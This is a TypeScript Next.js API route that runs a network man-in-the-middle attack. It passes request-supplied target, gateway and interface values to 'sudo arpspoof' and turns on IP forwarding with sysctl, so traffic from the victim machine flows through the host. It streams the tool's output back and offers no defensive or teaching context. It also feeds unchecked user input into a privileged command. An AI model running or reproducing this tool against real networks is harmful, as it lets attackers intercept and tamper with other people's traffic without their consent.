import { NextResponse } from 'next/server';
import { spawn } from 'child_process';

export async function POST(req: Request) {
  try {
    const { target, gateway, interfaceName } = await req.json();

    if (!target || !gateway || !interfaceName) {
      return NextResponse.json({ error: 'Target, Gateway, and Interface are required' }, { status: 400 });
    }

    const encoder = new TextEncoder();
    
    const stream = new ReadableStream({
      async start(controller) {
        try {
          // arpspoof -i <interface> -t <target> <gateway>
          // Note: This usually needs IP forwarding enabled on the host system.
          const args = ['-i', interfaceName, '-t', target, gateway];
          
          const proc = spawn('sudo', ['arpspoof', ...args]);
          
          controller.enqueue(encoder.encode(`[MITM] Starting ARP Spoofing...\n`));
          controller.enqueue(encoder.encode(`[MITM] Interface: ${interfaceName}\n`));
          controller.enqueue(encoder.encode(`[MITM] Poising target ${target} to believe we are ${gateway}\n\n`));

          // Also enable IP forwarding automatically for convenience if sudo is allowed
          spawn('sudo', ['sysctl', '-w', 'net.ipv4.ip_forward=1']);

          proc.stdout.on('data', (data) => {
            controller.enqueue(encoder.encode(data.toString()));
          });

          proc.stderr.on('data', (data) => {
            controller.enqueue(encoder.encode(data.toString()));
          });

          proc.on('close', (code) => {
            controller.enqueue(encoder.encode(`\n[MITM] Process stopped (Code: ${code})\n`));
            controller.close();
          });
          
          proc.on('error', (err) => {
            controller.enqueue(encoder.encode(`\nError starting arpspoof: ${err.message}. Is dsniff installed?\n`));
            controller.close();
          });

        } catch (err: any) {
          controller.enqueue(encoder.encode(`Fatal Error: ${err.message}`));
          controller.close();
        }
      }
    });

    return new Response(stream, {
      headers: {
        'Content-Type': 'text/event-stream',
        'Cache-Control': 'no-cache',
        'Connection': 'keep-alive'
      }
    });

  } catch (err: any) {
    return NextResponse.json({ error: 'Internal Server Error', details: err.message }, { status: 500 });
  }
}
